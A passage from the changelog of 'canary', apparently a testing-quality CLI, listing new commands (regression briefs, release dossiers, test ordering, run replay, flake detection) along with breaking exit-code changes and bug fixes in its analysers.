  fits more than one hypothesis is listed under each. Fidelity (`abstained` /
  `thin` / `history` / `history+diff`) and the denominator are always printed,
  and unread evidence is listed under Not checked. Advisory: exit 0 for every
  brief, 1 for a named input that cannot be read or an `--out` that cannot be
  written, 2 for usage. No `--strict`.
- **canary-judomaster: incident to regression test** (Refs #614).
  `canary judomaster brief` turns a pasted V8/Node or CPython stack trace (Slack
  quotes, code fences and ANSI tolerated) into a regression brief: the suspect
  frame resolved in the repository even from another machine's paths, the error
  signature, and a requirement for `/canary-write-test`.
  `canary judomaster verify` runs the generated test and grades it: `reproduced`
  (exit 0) only when it fails with the signature; a first-run pass is
  `not-reproduced` with a vacuity red flag and a wrong-reason failure is
  `failed-other-reason` (exit 1); a run that could not collect or run is
  `unverified — could not reproduce` (exit 3). `verify` runs only tests under
  `tests/generated/`. No LLM. Skill `canary-judomaster`; guide
  `docs/guides/incident-to-regression-test.md`.
- **canary-manhunter: release quality dossier** (#611). `canary manhunter`
  assembles the evidence a release already has into one markdown (and
  `--json-out` JSON) report. It covers run history, guardian coverage tiers and
  open findings, ci-ready, the katana quarantine ledger, a canary-sweep report,
  and a hand-kept `.canary/escapes.json`. Every section is FED, DARK (missing,
  unreadable, self-abstained or zero-denominator, with the reason) or EXCLUDED
  (`--exclude id=reason`). A derived Worth-your-eyes list puts dark sections
  first. Exit 0 complete, 1 any section dark, 3 nothing read. A sha256 content
  digest over the canonical payload is checked with `canary manhunter verify`.
  Emit-only: no network, never posts. Guide: `docs/guides/release-dossier.md`.
  An unreadable `.canary/` input (a directory at the path, a 0-perm file) is
  named in the ci-readiness section as `could not be read (EISDIR)`, the same
  words `canary ci-ready` prints, not as missing (#1136).
- **canary-savant reads PHP** (#1106). The static pass now scans PHPUnit
  (`*Test.php`) and WordPress (`test-*.php`) files. SV003 catches superglobal
  writes, `putenv`, `ini_set`, `date_default_timezone_set`, `define` (never
  restored) and WordPress hooks and options, and recognises their restores in
  `tearDown`/`tear_down` or `finally`, a matching `remove_filter` anywhere in
  the file, and a `WP_UnitTestCase` base's own hook/option restore. SV001
  catches `static`/`global`/column-0 arrays mutated in place, SV002 the
  class-scoped PHPUnit and WordPress setup pairs, and SV004
  `function testFirst()` in PHP files. `--confirm` declines PHP targets, even
  when a vitest or pytest config sits in the working directory. Python and JS
  findings are unchanged, except that a directory walk in any language now skips
  `vendor/`.
- **`canary doctor` voice line** (#340, slice 2). When a check fails, the human
  report ends with one Black Canary line under the summary, from
  `voice/lines.json` (`doctor.fail`), which the npm build now stages into
  `dist/voice/`. Passing and abstained runs stay unvoiced; `--json` and the exit
  code are identical with flavor on or off; `--no-flavor`, `CANARY_NO_FLAVOR=1`
  and `NO_FLAVOR=1` remove it. A conformance test keeps its selector in step
  with the test reporter's.
- **Voice reaches a real output: the `canary-test-reporter` Markdown footer**
  (#340, slice 1). A run with failures or flakes ends with one Black Canary line
  from the new `voice/lines.json`, chosen from the run's own counts so the same
  results give the same line; green runs stay unvoiced, per her profile.
  `CANARY_NO_FLAVOR=1`, `NO_FLAVOR=1` or `--no-flavor` removes it. The JSON
  report and exit code are byte-identical either way, and a missing lines file
  just means no footer (ADR 0031).
- **Did test ordering help? `record --order-plan` and `canary order --report`,
  plus the `canary-shiva` skill** (#460). A run recorded with a plan stores the
  plan's mode and time-to-first-failure estimates for the plan order and the
  declaration order (null when nothing failed). The report compares medians over
  the first 20 runs that had a failure, prints how many runs were not
  measurable, and stays `insufficient` until then. Canary's own `fleet-health`
  job now runs its suite in plan order and prints the report. The pytest adapter
  is split to #1030.
- **Vitest sequencer for `canary order`** (#460, phase 3). Import
  `canary-test-cli/vitest-sequencer` as `sequence.sequencer` and set
  `CANARY_ORDER_PLAN=<plan.json>` to schedule files in plan order. Unknown files
  run last and nothing is dropped; with no or an unreadable plan vitest's own
  order is used. vitest is an optional peer dependency (>=5). Canary's own suite
  uses it when the variable is set.
- **`canary order` ranks test files likeliest-to-fail first** (#460, phase 2).
  Scores each file from failures in the last 20 recorded runs (decayed by age),
  whether it changed since `--base`, and whether it imports a changed file (from
  `.canary/test-inventory.json`), and prints every term as a reason. Below 5
  recorded runs it falls back to diff-only or declaration order and says so. The
  plan is always a permutation of the input, checked before it is emitted. Exits
  0 with a plan, 2 on bad input, 3 when given no files. Advisory until the
  runner adapter lands. See `docs/guides/order.md`.
- **`canary-rewind` skill** (#461, PR 3 of 3). The interpretation layer over
  `canary rewind`: reads the fidelity table before the outcome, bounds every
  conclusion by what was restored (a `not-reproduced` result under a differing
  environment never becomes "it was flaky"), relays abstentions verbatim, and
  hands intermittent results to `canary history flaky` and canary-flake-hunter
  and order-dependent ones to canary-savant. Completes #461.
- **`canary rewind` replays a failed test from run history** (#461, PR 2 of 3).
  `canary rewind <run_id> --test <name>` checks the recorded commit out in a
  scratch worktree (fetching it once if missing, never substituting an
  ancestor), installs from the old lockfile, reruns the test's file `--repeat`
  times, and prints one row per dimension (commit, seed, order, environment,
  network, database, wall-clock) as `restored`, `not-restored` or
  `not-recorded`. The outcome is `reproduced`, `not-reproduced`, `intermittent`
  (with a hand-off to the flakiness tools) or `not-run`, alongside the nearest
  green run by first-parent commit distance. Vitest and Playwright only. Exits 0
  or 3 (abstained, with the reason), never 1; your checkout is never touched.
  See `docs/guides/rewind.md`.
- **`canary history record` captures replay context** (#461, PR 1 of 3). The
  history schema moves to v3, additively: each run gets a `replay` block (seed
  from the new `--seed` flag, never inferred; runner and version; Node, OS,
  arch; CI; and whether the commit came from `--commit`, `GITHUB_SHA` or
  `HEAD`), and each test gets its file's `start_index` when the vitest or
  Playwright report has start times. Unknown values are `null`, not defaults.
  The reader accepts v2 and v3 rows, so existing stores need no migration; older
  canary builds refuse v3 rows. See ADR 0030.
- **`canary briefing` writes a test charter for a human tester** (#593, PR1 of
  3). Turns a diff into the facts a tester works through: which files and lines
  changed, what the guardian's Tier-0 coverage pass could actually say about
  them, which test files statically import them (from
  `.canary/test-inventory.json`), and what was filtered out. Reuses `scopeDiff`,
  the guardian filter chain and the coverage ladder rather than re-deriving
  them, so the charter and the gate comment cannot disagree on the same PR.
  Advisory by construction — no pass/fail vocabulary, no status emoji, and the
  literal "not a gate" in its heading. Missing coverage reads "coverage
  unknown"; an empty, unparseable or fully-filtered diff abstains with exit 3
  (ADR 0009) rather than printing an empty charter. Never exits 1. See
  `docs/guides/mission-briefing.md`.
- **`canary history record` reads JUnit XML** (#963). A report whose root is
  `<testsuites>` or `<testsuite>` is detected by shape, so pytest `--junitxml`,
  jest-junit, Maven surefire and Gradle runs feed the same history store that
  `ci-ready` and `analyze` read. Each testcase is recorded as `classname::name`.
  `<failure>`/`<error>` map to failed, `<skipped>` to skipped, and `time` (in
  seconds) to `duration_ms`. Three retry encodings are recorded as `flaky`:
  surefire `flakyFailure`/`flakyError`, a `rerunFailure`/`rerunError` with no
  final failure, and the same test repeated in one report where the last attempt
  passed. Retries in any other encoding are recorded once per attempt. A report
  with zero testcases abstains (exit 3), and malformed XML exits 1. No new
  dependency: the in-repo XML scanner moved from the guardian to
  `ts/src/util/xml.ts` so `history` can use it.

- **`canary inventory`: ci-ready's coverage, assertion and critical-path checks
  now score** (#957). The new command writes `.canary/test-inventory.json` in a
  documented, versioned schema (`docs/guides/test-inventory.md`). Each test gets
  a static assertion depth: 0 (no assertion), 1 (only absence or
  trivial-presence assertions), or 2 (a shaped assertion). Each file gets its
  first-party import targets. It reuses `review-test`'s and `vacuity-check`'s
  enumeration rather than a second traversal. When zero tests are found it exits
  3 and writes nothing. `canary ci-ready` now scores coverage-depth,
  assertion-quality and critical-paths against the inventory, instead of
  skipping them with a message about a `canary coverage` command that never
  existed. A missing, invalid or zero-test inventory still skips, with the
  reason named.
- `canary history record` accepts a Playwright `json` reporter file, detected by
  shape. Playwright `flaky` (and failed-then-passed retries) are recorded as
  `flaky`, and each test and run carries `duration_ms`. JUnit XML is still
  unsupported (#963). `canary ci-ready` now scores `suite-runtime` as the p95 of
  recorded run durations against absolute 5/10-minute thresholds, and still
  skips when no run carries a duration (#956).
- **`canary gen-data`: seeded, schema-derived vitest fixtures** (#765, #1012).
  `canary gen-data --schema <path> --framework vitest [--seed n] [--out dir]`
  reads a JSON Schema and writes a literal-only module: a
  `build<Name>(overrides?)` that returns a fresh object, and a `<name>Cases`
  array of boundary, locale/timezone and unexpected-shape cases, capped at 50.
  The same seed (default 765) gives the same file. Anything the generator cannot
  honour (`$ref`, `allOf`, `pattern`, `minItems`, `uniqueItems`, `anyOf`
  together with `oneOf`, an integer range with no integer in it, and more)
  becomes an `unresolved` field with a reason instead of a wrong default (#1014,
  #1035); an unresolved required field throws unless you pass it as an override.
  Union cases from the first member that a sibling member accepts are dropped,
  so a fixture never asserts a rejection the schema would accept (#1039, #1095).
  The output is checked by canary-blackhawk and canary-savant before it is
  written. Exit 0 written, 1 self-check findings, 2 usage, 3 abstained; `--json`
  prints JSON on every exit. pytest is not supported yet (exit 2).
- **`canary guardian mutation`: diff-scoped mutation report, behind an abstain
  guard** (Refs #486, #1043). Maps a StrykerJS JSON report (`--report`) onto the
  guardian's diff scope, attributes each kill to a test, caps the run at 150
  mutants, honours `// canary:allow-mutant <reason>`, and always prints its
  denominator. Exit 0 all killed, 1 survivors, 3 abstained. The installed
  `@stryker-mutator/vitest-runner` cannot kill a mutant on vitest 5
  (stryker-js#6210), so while that holds the command abstains naming the
  upstream issue and never reports a survivor. Zero mutants, no coverage, an
  unreadable report or no runner also abstain with a reason. Advisory.
- **`canary adoption`: local adoption signals from guardian records** (#491,
  #1041). `canary adoption [--dir <path>] [--branch <name>] [--json]` reads the
  guardian's `.harness/analyses/` records and local git history and reports PRs
  merged over unaddressed findings, suppression use, the gate distribution, tier
  degradation and findings per PR, each with its denominator. A signal with
  nothing to count prints `abstained`; whether a workflow is disabled lives in
  the Actions API and prints `not measured`. Read-only, always exits 0, sends
  nothing anywhere. Guide: `docs/guides/adoption-signals.md`.
- **canary-misfit: seeded resilience injection with per-flow verdicts** (#592,
  #1042). A Playwright `page.route` fixture injects `latency`, `error` (5xx),
  `abort` and `network` faults from a profile (named envelopes `slow-3g`,
  `fast-3g`, `regional-edge`, `satellite`), and
  `canary skills run canary-misfit -- --profile <p> --results <r>` grades each
  flow `graceful`, `degraded` or `shattered`. Each decision depends only on the
  seed, the fault and the request identity, never arrival order, so a parallel
  run replays exactly; every report prints the seed and a reproduce command.
  Flows no fault touched are `unexercised` and leave the denominator; zero
  exercised flows prints `ABSTAINED:`. Advisory; under `--strict`, 1 shattered,
  3 abstained.
- **canary-sweep: axe findings deduplicated by component, not page** (#594,
  #1046). `canary skills run canary-sweep -- --results <axe-json-or-dir>`
  post-processes axe-core output from any producer: one bad button in a shared
  header across forty pages is one finding with `occurrences: 40` and the page
  list. Components are read from explicit `data-component` / `data-testid` /
  `data-test` / `data-qa` markers only; unmarked nodes are counted as
  unattributed, not guessed. WCAG criteria come from axe's tags. It does not
  crawl or scan pages; `--routes` names the routes it expected and did not
  receive. Zero violations with no evidence axe evaluated anything abstains.
  Advisory; under `--strict`, 1 violations, 3 abstained.
- **canary-signal: QA impact digest** (#609, #1124).
  `canary skills run canary-signal -- --history <store>` reads the run-history
  store and the katana ledger and prints a markdown digest plus a chat-ready
  block for a window (`--days`, `--until`): tests executed, failures on other
  branches, failures that reached `main`, flaky tests and the quarantine trail.
  The sample line comes first, fewer than 3 runs prints `THIN SAMPLE`, and a
  metric with a zero denominator prints `ABSTAINED` with the reason, never `0`.
  Sources it could not read, and production escapes (no canary store records
  them), are listed as not measured. Emit-only: no network, never posts.
- **`canary history gaps` (canary-clocktower): which history consumers your
  store actually feeds** (#610, #1127). For the local NDJSON store (`--path`),
  reports each of 9 consumers (screech, ci-ready runtime, flaky, flaky-area,
  failure categories, order, rewind and more) as fed, partial, dark or
  unmeasured, field by field with denominators, and names skipped and opt-in
  consumers. Exit 0 every measured consumer fed, 1 something dark or partial or
  an unreadable store, 3 a missing or empty store. Gap list:
  `docs/guides/history-gaps.md`.
- **`canary history record` fills `area` and `failure_category`** (#1125,
  #1135). `area` maps each test file to an area in
  `.canary/critical-areas.json`; when that file is absent, unreadable, empty or
  maps none of the run's tests, `record` prints `note: area not recorded: …` on
  stderr and leaves it unset. `failure_category` is set on failed and flaky
  tests that carry error text, using canary-fail-fast's categories (`schema`,
  `auth`, `server`, `client`, `timeout`, `network`, `other`); a test with no
  error text gets none rather than a guessed `other`. The Playwright reader now
  keeps a flaky test's last failing error text. The exit code does not change.
- **`canary history trim --keep <n>`** (#1024, #1073). Keeps the newest `n` runs
  by timestamp and writes the survivors back byte for byte; a store already at
  or under `n` is not rewritten. `history record` still only appends, so nothing
  is dropped unless you run `trim`. `--keep 0` is a usage error (exit 2), and a
  configured remote store is refused (exit 1) rather than silently left alone.
  Canary's own `fleet-health` job trims its cached store to 50 runs.
- **canary-blackhawk reads PHP test files** (#1107, #1116). PHPUnit `*Test.php`
  and WordPress `test-*.php` files are scanned with PHP-only token sets for
  BH001-BH004 (`time()`, `date()`, `sleep()`, `strtotime`, Carbon,
  `current_datetime()`, `DAY_IN_SECONDS` arithmetic and more). PHP tokens never
  fire on other languages and the reverse. `ClockMock`, `@group time-sensitive`,
  php-mock, Carbon `setTestNow` and the WordPress `pre_option_gmt_offset` /
  `pre_option_timezone_string` filters count as a frozen clock. Pinning to `UTC`
  or the `C` locale is not flagged. Tokens in strings and comments are ignored.
  Before this, a PHP suite scanned zero files.
- **Guardian `coverageExempt`** (#883, #952). Globs under
  `canary.guardian.coverageExempt` (bare, or `{ "glob", "reason" }`) name trees
  with no coverage instrumentation. Their files leave the coverage-tier
  denominator, so they are neither stale nor a scope gap, and are still judged
  at the graph and heuristic tiers. The skip is always disclosed: an all-exempt
  PR reads `⚠️ coverage skipped: N file(s) coverage-exempt (<globs>)`, and a
  mixed PR never shows a plain ✅. A malformed entry warns.
- **canary-ci-ready and canary-failure-impact ask whether the configured
  accounts still exist** (#1100, #1103). On an auth, permission or configuration
  failure both skills now check the repo's configured accounts against the user
  catalog before suggesting another user, and report `all-present`,
  `some-missing`, `all-missing` (an account-provisioning problem, not a test
  defect) or `cannot-verify` with the reason. No catalog, an unreachable
  catalog, an empty catalog or zero configured accounts is `cannot-verify`,
  never a pass. `user_catalog_skill` in `.canary/company.json` is now a
  validated field; it used to be warned about as unknown and dropped.

### Changed

- **canary-judomaster: exception chains, runner cwd, no runner fetch, mock
  warning** (Refs #1138). `canary judomaster brief` lists a chained exception
  (V8 `[cause]:`, CPython `raise ... from` and "During handling") with the root
  cause marked and named in the requirement; the signature and suspect stay on
  the reported error. An unchained brief is unchanged, except that a Node frame
  ending in `{` (an error with own properties) is no longer dropped. `verify`
  runs the runner from `--root` and with `npx --no` instead of `npx --yes`, so a
  runner the project lacks is `unverified — could not reproduce` (exit 3) naming
  it, never downloaded. With `--brief`, a test that mocks the suspect module
  prints a `WARNING:` (verdict unchanged; softer for a partial mock or a patched
  dependency inside the module). Frame and `tests/generated` containment use
  `path.relative`, so `--root /` resolves frames.
- **canary-setup-harness: a six-workflow baseline, and no advice that makes a
  required check abstain** (#1143, #1159; #1122, #1123, #1134; #1155, #1165;
  #1160, #1163). The baseline for a new project is now six required workflows:
  the five harness workflows plus `guardian.yml`, with steps to wire it up.
  `leak-gate.yml` (a public repo with an identifier denylist) and
  `validate-plugin.yml` (a repo that ships a Claude plugin) are listed as
  conditional, each with its condition. Step 4 used to recommend a `paths:`
  filter on `docs-lint.yml`, which produces required checks; a required check
  behind a path filter never reports on a PR outside those paths, so the PR
  waits forever. It now says required workflows run unfiltered.
  `check-phase-gate` is dropped from the gates it lists: with no phase-gate
  configuration it prints "skipping" and exits 0, a pass over zero items. The
  list of edits an adopter makes to the stock `guardian.yml` now includes
  dropping or replacing its base-coverage lookup of canary's own
  `ts-coverage-lcov-<sha>` artifact.
- **canary-question: neutral category signal ids** (#1142). The evidence-row
  signal `category-env` is replaced by `category-timeout`, `category-auth` and
  `category-network`, and each keeps its support list. `timeout` and `auth` also
  support a defect in the system under test, so an id that named only the
  environment read as a lean, and canary-question never prints one (recorded as
  decided in #1141). This is not a breaking change for any published consumer:
  `category-env` was never in a release (canary-question landed on 2026-09-29,
  #1137, after v8.0.0), so 9.0.0 is the first release with these ids and there
  is no alias. A test now asserts that no signal id in the SKILL.md table names
  a hypothesis it does not exclusively support.
- **canary-question's failure categoriser is pinned to canary-fail-fast**
  (#1140). The skill's copy of the categorisation rules is now checked by
  behaviour against canary-fail-fast's `categorizeFailure`, over shared samples
  that produce all seven categories. The samples hit every alternative of every
  rule on its own, and every pair of rules together. So if one copy drops,
  narrows or reorders a rule and the other does not, a test fails. A new
  alternative is caught once a sample exercises it. Before this, the only
  safeguard was a comment asking for the two copies to be kept in sync by hand.
- **`vacuity-check` discloses both denominators on every verdict** (#1084).
  Every summary line — clean pass, findings, or abstention — now carries
  `[N file(s) resolved, M test(s) scanned]`, and `--json` gained a `files` field
  alongside `checked`. `checked` counts tests, so on its own it could not
  distinguish "the glob resolved nothing" from "the files it resolved held no
  runnable test": both printed zero, and a clean sweep named only its test
  count. The exit-code half was already correct (a zero denominator has always
  exited 3 here, per ADR 0009); what was missing was the number that makes a
  collapsed denominator locatable rather than merely loud. Additive — the JSON
  envelope keeps every existing field, and exit codes are unchanged.
- **BREAKING: `migrate --check` with no overlay exits 3, not 0** (#1065, same
  class as #1057). When no overlay could be resolved, the gate printed
  `No overlay to check against.` on **stdout** and exited **0** — nothing had
  been checked, but the exit code was indistinguishable from "checked and
  clean", so a caller running `canary migrate --check && ...` proceeded as
  though freshness had been verified. With no overlay there is no comparison
  basis, so the denominator is zero and the run has **abstained**: it now exits
  **3** per ADR 0009, which reserves 3 CLI-wide for that and already covers the
  sibling case of a resolved overlay matching zero skills. The notice moves to
  **stderr**, since it is a diagnostic rather than the report a `--json` caller
  parses off stdout (#1040's rule); under `--json`, stdout is now empty for this
  path. A script treating any non-zero as failure will now fail on a repo with
  no tracked overlay — that is the doctrine working, and the fix is to track one
  (`canary overlay add`) or pass `--from <overlay>`.

- **BREAKING: the rest of the CLI's hidden failures — `init` on an unsupported
  framework, and errors on stdout** (#1040, follow-up to #1007).
  `canary init <known-framework-with-no-template>` (scaffolder status
  `unsupported`) now exits **2** with its guidance on **stderr**; it previously
  exited **0**, so a script saw success when nothing had been scaffolded.
  `migrate`, `heal-test` and `ticket-update` already exited 1 on failure but
  printed the error on **stdout**, mixing it into captured data while a caller
  watching stderr saw nothing — their failure reports now go to stderr.
  `canary run` now passes the test runner's **stderr through to stderr** instead
  of echoing it on stdout, so runner diagnostics can be separated from output;
  canary's own `Result: Failure (Exit N)` line stays on stdout. Informational
  and success-path output on these commands is unchanged. Scripts that parsed
  any of these error messages out of stdout must read stderr instead.

- **BREAKING: `canary run` and `canary init` exit non-zero on failure** (#1007).
  `canary run <file> <framework>` now exits **1** when the test it ran failed
  (any non-zero runner exit; the runner's own code is still printed as
  `Exit N`). `canary init <unknown-framework>` now exits **2** (usage error) and
  writes the error and the supported-framework list to **stderr** instead of
  stdout. Both previously exited 0, so `canary run ... && deploy` went ahead
  after a red test. Scripts that relied on exit 0 from a failing run must now
  tolerate the non-zero code explicitly.

- **`canary history record` stores a repo-relative `test_file` and an honest
  `commit_sha`** (#1021, ADR 0029). `test_file` is now the path relative to the
  git top-level with `/` separators, the form `git diff --name-only` prints, for
  vitest, Playwright (resolved against the report config's `testDir`) and JUnit
  reports. A path that cannot be made so is kept as written and counted: the
  success line prints `unjoinableTestFiles: n of m` and `--json` carries
  `unjoinableTestFiles`. Inside a git repository where `HEAD` resolves, `record`
  refuses `commit_sha: 'local'` and records `HEAD`, with a note on stderr. No
  schema version change; rows written earlier keep their old values.
- **BREAKING: cross-run pass/fail alternation is detected, and the flake
  surfaces rank and judge on `max(flake_rate, flip_rate)`** (#604, Phase 2).
  `flake_count` only ever increments on the within-run `flaky` status, which the
  vitest reader never writes, so a test going passed, failed, passed, failed
  ACROSS runs had `flake_count: 0` and appeared nowhere. That population is the
  one #604 was filed for.

  - `canary history flaky` and `canary analyze flaky` rows gain `flip_count`,
    `flip_rate_pct`, `observed` (definitive `passed`/`failed` observations) and
    `alternating`. A test is `alternating` only with at least **2 flips**
    (changed and changed back) at or above the rate threshold — one flip is a
    step change, which `analyze regression-candidates` already owns.
  - **BREAKING `--json`**: the envelope gains `flips_measured`. A row now
    appears if it crosses the threshold on EITHER axis, and both flaky surfaces
    rank on `max(flake_rate_pct, flip_rate_pct)`, so an alternator at 60% flips
    is no longer buried under a retry-flake at 20%.
  - **BREAKING human output**: the flaky table gains `Flip %` and
    `Flips/Observed` columns.
  - `alternating` is three-valued: `true`, `false`, or `null` for UNKNOWN when
    the test has fewer than **8** definitive observations — too thin a sample to
    call clean. A positive finding needs no minimum.
  - `canary ci-ready`'s flakiness check now judges its 10% threshold on
    `max(flake, flip)` and names the axis in its reason
    (`worst is <test> at 100% on cross-run flips`). Its clean-window reason
    reads `0 flaky or alternating tests across N run(s)`.
  - The **Supabase** backend measures no flips: `flips_measured` is `false`, the
    row fields stay ABSENT rather than zero, and the flip cells render
    `UNKNOWN`.
  - `queryFlaky` now orders runs by `timestamp` before windowing (a flip is only
    meaningful in time order; the NDJSON file is in append order, so a
    backfilled run could previously invent or hide a transition). Runs with no
    timestamp keep their append order.

- **BREAKING: the flake surfaces disclose their window, and a thin one no longer
  reads as healthy** (#604, Phase 1). `canary history flaky` and
  `canary analyze flaky` used to print a green
  `No tests above 10.0% flake rate in the last 30 runs.` over a store holding
  two runs, and `canary ci-ready`'s flakiness check returned `pass` with
  `0 flaky tests across 2 run(s)`. Zero findings out of two runs is an
  abstention, not a clean suite (ADR 0009), so:

  - **BREAKING `--json`**: both flaky commands now emit an OBJECT instead of a
    bare row array — `window_requested`, `runs_read`, `sufficient`,
    `flaky_measurable`, `rows` and `disclosures`. The rows themselves are
    unchanged, under `rows`; consumers that indexed the top-level array must
    read `.rows`.
  - Every human flaky output opens with `read N runs (window W)`, and the green
    all-clear line is printed only over a window of at least **10 runs**. Below
    that it reports `insufficient history: N of 10 runs`.
  - `canary ci-ready`'s flakiness check `warn`s (never passes) below 10 runs,
    naming the run count. Zero runs still `skip`s, and a test at or above the
    10% threshold still fails whatever the window size.
  - A window whose every run came from the **vitest** reader now says
    `retry flakes not measurable (vitest has no flaky status)` rather than
    reporting `0` — the vitest reader never writes the `flaky` status, so that
    zero is structural, not measured. `canary history record` stamps
    `reporter_format` on each local run so read-time surfaces can tell the two
    apart; legacy unstamped runs read as `unknown`, never as measurable.
  - The **Supabase** backend cannot report which runs a flake query read, so
    `runs_read` and `sufficient` are `null` there and no clean verdict over
    remote rows is a pass.

  Cross-run pass/fail alternation (the other half of #604) is not in this
  change.

### Fixed

- **canary-cassandra `VAC-001` compares whole call expressions** (#1171). Both
  sides were compared after string contents were blanked, so
  `score(9, 0, "severe")` and `score(9, 0, "unknown")` collapsed to the same
  text and two different calls were reported as a `critical` self-comparison.
  The sides are now compared as callee plus normalised arguments, string
  contents included. Identical calls on both sides, including no-argument
  `expect(f()).toBe(f())`, are still `VAC-001`. On canary's own `ts/test` this
  removes 5 of 6 `VAC-001` findings; the one left is a genuine `f()` vs `f()`.
- **canary-cassandra `VAC-002` follows a same-file helper one level, and
  abstains past that** (#1170). A helper wrapped across lines
  (`const parse = (...a) =>\n  parseArgv(a)`) was cut off at the first line
  break, so tests calling it were reported as never invoking their target. A
  `function` with an object return type had that type's `{` taken for its body,
  with the same result. A test calling a same-file helper whose own body names
  the target now counts as invoking it. When the target is more than one helper
  deep, or the helper's body cannot be resolved, `VAC-002` abstains for that
  test: there is no finding, a `skipped` entry gives the reason, and the test is
  counted. The count is `vac002_abstained` in the skill's `--json` summary and
  an `N test(s) abstained on VAC-002` line in text output. A `function` helper's
  body now ends at its own closing brace instead of at the next declaration, so
  a helper that never reaches the target can no longer take credit for the test
  below it. That is why some real `VAC-002` findings that were hidden now show.
  On canary's own `ts/test`, `VAC-002` goes from 145 to 124, and 147 tests
  abstain.
- **`canary ci-ready` no longer crashes on an unreadable run-history store**
  (#1132). A directory or 0-perm file at `test-results/reports/history-v2.jsonl`
  threw a raw EISDIR/EACCES stack, the shape #1129 fixed for the `.canary`
  inputs. Flakiness and suite runtime now `skip` with
  `<path> could not be read (<code>)` and the exit code follows the normal
  contract. The release dossier (`canary manhunter`) had scored the same store
  as absent ("no runs recorded"); it now shows ci-ready's reason, and an
  abstained ci-readiness section names every skip reason. A corrupt or
  unsupported-schema store still threw at this point; see #1156 below.
- **`canary ci-ready` no longer crashes on a corrupt or unsupported-schema
  run-history store** (#1156). Invalid JSON, a line that is not a JSON object,
  or an unsupported `schema_version` in `history-v2.jsonl` threw a raw stack.
  Flakiness and suite runtime now `skip` with
  `<path> could not be parsed (line N: invalid JSON)` or
  `<path> has unsupported schema <v> (line N; supported: 2, 3)`, and the exit
  code follows the normal all-skip / incomplete contract. One bad line skips the
  whole store; the readable lines are never scored without it. The release
  dossier passes the same reason through instead of going dark. Only an error
  that is not a content problem still darkens it. `NdjsonHistoryStore.readAll`
  now throws a typed `HistoryContentError` that names the line, and a `null`,
  number or array line is refused as corrupt instead of read as a legacy row.
- **Installing a skill's dependencies no longer freezes it** (#1066).
  `hashSkillDir` walked the whole deployed-skill tree, so `node_modules` counted
  toward the hash: running `npm install` in a skill's `scripts/` dir — which a
  skill declaring a runtime dependency instructs you to do when it is missing —
  made `canary migrate` report that skill as locally edited and refuse every
  later update. Using a skill and keeping it updatable were mutually exclusive,
  and the staleness was silent: `canary overlay update` reports success because
  deploying is the separate `migrate` step that then refuses. One consuming repo
  had all 7 skills frozen this way for months, missing dependency bumps and a
  correctness fix. `node_modules`, `.git`, `__pycache__` and `.venv` are now
  excluded from the hash; genuine edits to authored files are still detected,
  and a _file_ named `node_modules` still counts. This diverges from the Python
  oracle for trees containing those directories — deliberately, since the oracle
  has the same bug; the parity golden (a clean tree) is unchanged.

- **The `refresh-baseline` label now fixes a stale arch floor** (#1013).
  `scripts/refresh-arch-baseline.mjs` previously acted only on a `check-arch`
  regression, so on a PR where only `arch-baseline-freshness` was red it said
  "nothing to refresh", exited 1 and pushed nothing. It now also raises any
  floor more than one tolerance-width below the highest accepted allowance to
  that allowance, leaving `violationIds` untouched. The freshness test imports
  the same `staleFloors` rule.

- **`vacuity-check` no longer reports `import-inferred` VAC-002 on E2E specs**
  (#971). A Playwright or WebDriver spec drives `page`/`browser`/`driver`, so
  its target is the application and it references none of its first-party
  imports by construction. On one E2E suite that produced 70 false positives in
  128 tests, burying 10 real no-assertion findings. When a file imports a
  browser-driver package (`@playwright/test`, `playwright`, `@wdio/*`,
  `cypress`, `selenium-webdriver`, `appwright`), or a test destructures a
  `page`/`browser`/`driver` fixture, the finding is now counted as a skip:
  `N test(s) [E2E context, target is the application]`. `annotated` VAC-002,
  unit-test files and the no-assertion skip are unchanged.
- **`canary skills run` resolves relative paths against the caller's directory**
  (#955). Code-bearing skills were spawned with their own install directory as
  cwd, so `-- tests/unit` (the form each `SKILL.md` documents), katana's
  `--repo`/default `.`, and fail-fast's `--config` all failed. They now run in
  the caller's cwd. `canary-savant`, `canary-blackhawk` and `canary-cassandra`
  now exit **2** (usage error) on a path that does not exist, instead of 1, so a
  typo can no longer read as "findings" under `--strict`. Each skill's SKILL.md
  documents the exit 2 (#974).
- **`canary migrate` refuses two workflow templates that would install to one
  filename** (#1008; #1000, #1096, #1102). Two declared templates sharing a
  basename (say `templates/api/guardian.yml` and `templates/e2e/guardian.yml`)
  both landed on `.github/workflows/guardian.yml`: the dry run promised both,
  apply installed the first and told you to re-run with `--force`, which would
  have overwritten it. `--dry-run` and `--apply` now abort before writing
  anything, naming both source paths and the rename remedy. The same source
  declared twice installs once, silently. `migrate --check` reports the
  collision instead of crashing: it is the one workflow status that reaches the
  verdict (`in_sync: false`, exit 1), because it is the overlay's defect, not an
  edit the consumer made.
- **A negated phrase no longer classifies as the thing it negates** (#1080,
  #1092). "No snapshot testing — assertions only" in a Vitest request matched
  the `visual` keyword, so the recommender reached for a visual-regression tool.
  A keyword is now ignored when `no`, `not`, `without`, `avoid`, `never` or
  `don't` sits in the three words before it in the same sentence. A request that
  does ask for snapshot, contract or mutation testing still classifies as that.
- **`review-test` FLAKE-002 no longer fires on Playwright's
  `test.setTimeout(ms)`** (#1088, #1090). That call sets a per-test time budget,
  not a timer, but it was reported as a critical sleep and could fail a CI gate
  on correct code. Bare `setTimeout(...)`, `window.setTimeout(...)` and other
  receivers still fire.
- **`vacuity-check` VAC-001 catches self-comparisons with a call on the expected
  side** (#1076, #1077). The expected side was matched only when it had no
  parentheses, so `expect(res.status()).toBe(res.status())`, which cannot fail,
  went unreported. Both sides are now read with the same balanced-paren walk.
  `expect(v).not.toBe(v)` is still not flagged.
- **`canary history flaky --window` and `history summary --runs` reject values
  below 1** (#1002). `0` or a non-number read every run in the store and exited
  0; it is now a usage error (exit 2), as `canary analyze` already did.
- **`canary history summary` picks the most recent runs by timestamp** (#1003).
  It took the last rows in append order, so a backfilled old run appended last
  was reported as the newest. The `runs` list is now in time order.
- **Guardian finding permalinks percent-encode the path** (#996). A file named
  `src/my file.ts` produced a link that markdown cut at the space. Spaces, `#`,
  `?` and `%` are now encoded; the displayed path is unchanged.
- **Guardian scopes every file in a plain unified diff** (#997). A diff with no
  `diff --git` lines (`diff -u`, or one passed via `--diff` or stdin) never left
  its first hunk, so later files' lines were attributed to the first file. A
  hunk now ends when its `@@` line counts are used up.
- **Guardian's lcov reader accepts Windows paths** (#1006). `SF:src\foo.ts`
  never matched a diff path, so the file quietly fell to a lower coverage tier
  even though a report was supplied. Backslashes are normalised, as the
  Cobertura reader already did.
